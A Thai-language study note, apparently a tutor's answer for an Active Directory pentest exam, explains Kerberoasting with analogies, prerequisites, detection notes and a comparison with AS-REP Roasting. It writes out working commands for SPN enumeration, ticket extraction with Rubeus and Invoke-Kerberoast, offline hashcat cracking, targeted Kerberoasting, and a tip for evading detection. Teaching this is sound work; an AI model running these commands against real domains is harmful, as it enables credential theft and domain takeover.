## 🎯 อยู่ที่ขั้นตอนไหน (Attack Phase)

- **Credential Access** — ท่านี้พิเศษมากเพราะ **user ธรรมดาที่เพิ่ง login เข้าโดเมนได้ ก็ทำได้เลย** ไม่ต้องมีสิทธิ์พิเศษอะไรเลยแม้แต่นิดเดียว
    
- เปรียบเทียบ: ระบบ Kerberos มีกฎว่า **"ใครก็ตามที่เป็นสมาชิกของโดเมน มีสิทธิ์ขอ 'ตั๋วเข้าใช้บริการ' (Service Ticket) ของ service ไหนก็ได้ในโดเมน"** — ตั๋วนี้จะถูก**เข้ารหัสด้วยรหัสผ่านของ service account นั้น** ก่อนส่งมาให้
    
    Kerberoasting คือการที่คุณ **"ขอตั๋วมาเก็บไว้ แล้วเอาไป crack รหัสผ่านออกจากตั๋วที่บ้าน"** — เหมือนคุณเป็นสมาชิกห้องสมุด แล้วมีสิทธิ์ขอ "กล่องล็อค" ของห้องเก็บของทุกห้องมาได้ตามกฎ (ซึ่งปกติทำได้อยู่แล้ว) จากนั้นเอากล่องล็อคนั้นกลับบ้านแล้วค่อยๆ งัดเปิดดูว่ารหัสคืออะไร — บรรณารักษ์ไม่รู้ว่าคุณแอบงัดกล่องอยู่ที่บ้านเลย!
    

## 🔑 เงื่อนไขที่ต้องมี (Prerequisites)

- [ ] สิทธิ์ที่ต้องมี: **Domain User ธรรมดา** (แค่นั้นพอ!)
- [ ] เครื่องมือที่ต้องมี: PowerView, Rubeus หรือ Invoke-Kerberoast
- [ ] เงื่อนไขที่ต้องมีใน environment: ต้องมี **account ที่ตั้งค่า SPN (Service Principal Name)** ไว้ — account พวกนี้มักเป็น service account เช่น SQL Server, IIS, Exchange

> 💡 **SPN คืออะไร:** เปรียบเหมือน **"ป้ายชื่อร้าน"** ที่บอกว่า account นี้คือ service อะไร อยู่ที่เครื่องไหน เช่น `MSSQLSvc/sql01.corp.local:1433` บอกว่า "นี่คือ SQL Server อยู่ที่เครื่อง sql01 port 1433" — Kerberos ใช้ SPN นี้ตอนออกตั๋ว และจะเข้ารหัสตั๋วด้วยรหัสผ่านของ account ที่มีป้ายนี้อยู่

## ⚔️ คำสั่งโจมตี (Attack Command)

**ขั้นที่ 1: หา account ที่มี SPN ตั้งไว้ (เป้าหมายของเรา)**

```powershell
# PowerView
Get-DomainUser -SPN | Select SamAccountName, ServicePrincipalName

# หรือใช้ built-in
setspn -T corp.local -Q */*
```

**ขั้นที่ 2: ขอตั๋ว (Service Ticket) ของ account เหล่านั้นมาเก็บ**

**วิธีที่ 1: Rubeus (นิยมที่สุด)**

```powershell
# ดึงทุก SPN พร้อมกันเลย บันทึกเป็นไฟล์
C:\AD\Tools\Loader.exe -path C:\AD\Tools\Rubeus.exe -args "kerberoast" "/outfile:hashes.txt"
```

```powershell
C:\AD\Tools\Loader.exe -path C:\AD\Tools\Rubeus.exe -args kerberoast /user:svcadmin /simple /rc4opsec /domain:dollarcorp.moneycorp.local /outfile:C:\AD\Tools\hashes.txt 
```

```
 /enctype:rc4
```

**วิธีที่ 2: Invoke-Kerberoast (PowerShell)**

```powershell
Invoke-Kerberoast -OutputFormat Hashcat | Select-Object Hash | Out-File -FilePath hashes.txt
```

**ขั้นที่ 2: เอา hash ที่ได้ไป crack offline (บนเครื่องตัวเอง)**

```powershell
# ใช้ Hashcat (mode 13100 = Kerberos TGS-REP)
hashcat -a 0 -m 13100 hashes.txt wordlist.txt
```

> เปรียบเทียบ: ขั้นนี้คือการ **"งัดกล่องล็อคที่บ้าน"** — ทำนอก network เป้าหมายได้เลย ไม่มีใครจับได้ว่ากำลัง crack อยู่

## ✅ ผลลัพธ์ที่ได้ (What You Get)

- **รหัสผ่านจริงๆ ของ service account** (ถ้า crack สำเร็จ)
- service account มักมีสิทธิ์สูงกว่า user ธรรมดา บางตัวเป็น **Domain Admin** ด้วยซ้ำ (เพราะ admin ขี้เกียจแยก account)
- บางตัวไม่มีสิทธิ์สูง แต่เอาไปใช้เป็นจุดเริ่มต้น lateral movement ต่อได้

## ➡️ ขั้นต่อไป (Next Step / Attack Path)

- crack ได้รหัสผ่านของ service account ที่เป็น Domain Admin → **[[DCSync]]** → **[[Golden Ticket]]** ได้เลย
- crack ได้รหัสผ่านของ service account ธรรมดา → ใช้ login เข้าเครื่องอื่น หรือหา ACL ที่น่าสนใจต่อ → **[[ACL Abuse]]**
- ถ้า crack ไม่ได้ (รหัสผ่านแข็งแกร่งเกินไป) → ลองดูว่า account นั้นมี ACE น่าสนใจไหม → **[[ACL Abuse]]**

## 🛡️ ร่องรอยที่ทิ้งไว้ (Detection Notes)

- **Event ID 4769** (Kerberos Service Ticket Request) — ทุกครั้งที่ขอตั๋ว จะมี event นี้ขึ้น แต่ปัญหาคือ event นี้เกิดขึ้นปกติอยู่แล้วตลอดเวลาใน AD จึงหา signal จาก noise ได้ยาก
- สัญญาณที่ผิดปกติที่ Blue Team มองหาคือ **user คนเดียวขอ Service Ticket ของหลาย SPN ในเวลาสั้นมาก** (ปกติ user ธรรมดาไม่ขอตั๋วทีละเป็นสิบ)
- Rubeus มี option `/opsec` ช่วยทำให้ request ดู "ปกติ" กว่า default

## 💡 จุดที่ต้องระวัง / คำถามที่ชอบออกสอบ

- **คำถามฮิตที่สุด:** "Kerberoasting ต่างจาก AS-REP Roasting ยังไง?" → นี่คือคู่ที่ข้อสอบชอบเอามาสลับกันบ่อยมาก ตอบได้เลยว่า:

| |Kerberoasting|AS-REP Roasting|
|---|---|---|
|**เป้าหมาย**|account ที่มี **SPN**|account ที่ปิด **Pre-Authentication**|
|**สิทธิ์ที่ต้องมี**|Domain User ธรรมดา|ไม่ต้องมี account เลยก็ได้!|
|**ตั๋วที่ขอ**|**TGS** (Service Ticket)|**TGT** (ขั้นแรกสุด)|
|**เข้ารหัสด้วย**|รหัสผ่านของ **service account**|รหัสผ่านของ **user นั้นเอง**|
|**พบบ่อยไหม**|บ่อยมาก (service account เยอะ)|น้อยกว่า (ต้องตั้งค่า misconfiguration)|

- **จุดที่คนพลาดบ่อย:** Kerberoasting **ไม่ได้ crack รหัสผ่านจาก network** แต่ crack **offline จากตั๋วที่ดึงมา** — ดังนั้นถ้า service account ตั้งรหัสผ่านแข็งพอ (random, ยาว) ก็ crack ไม่ได้ ท่านี้ก็ไม่มีประโยชน์
    
- **ทำไม service account ถึงมักรหัสผ่านอ่อน?** → เพราะส่วนใหญ่ตั้งครั้งเดียวแล้ว**ไม่เปลี่ยนเลยหลายปี** (บาง account รหัสไม่ expire ด้วยซ้ำ) เพราะกลัว service หยุดทำงานถ้าเปลี่ยนรหัสแล้วลืมอัพเดตที่ service
    
- **Targeted Kerberoasting:** ถ้ามี **GenericWrite** บน user ธรรมดา (จำ ACL Abuse ได้ไหมครับ?) สามารถ **ใส่ SPN ให้ user คนนั้นก่อน** แล้วค่อย Kerberoast — ทำให้ Kerberoast ได้แม้ account เดิมไม่มี SPN
    

```powershell
# ใส่ SPN ให้ user ที่เรามี GenericWrite บนนั้น
Set-DomainObject -Identity TargetUser -Set @{serviceprincipalname='fake/NOTHING'}

# แล้วค่อย Kerberoast
Rubeus.exe kerberoast /user:TargetUser /outfile:targeted.txt
```

---

**ภาพรวม attack chain อัพเดตล่าสุด:**

```
Domain User ธรรมดา (จุดเริ่มต้น)
        │
        ▼
หา account ที่มี SPN (GetDomainUser -SPN)
        │
        ▼
ขอ Service Ticket มาเก็บ (Rubeus kerberoast)
        │
        ▼
Crack offline (Hashcat mode 13100)
        │
        ├──> service account เป็น DA → DCSync → Golden Ticket
        │
        ├──> service account ธรรมดา → Lateral Movement
        │                              หรือ ACL Abuse ต่อ
        │
        └──> มี GenericWrite บน user → ใส่ SPN เอง
             แล้วค่อย Kerberoast (Targeted)
```

อยากเรียนต่อเรื่อง **AS-REP Roasting** เลยไหมครับ? เพราะเป็นคู่แฝดกับ Kerberoasting พอดี หรือถ้าอยากข้ามไปเรื่อง **BloodHound** วิธีใช้หา attack path ทั้งหมดที่เรียนมาก็ได้เลยครับ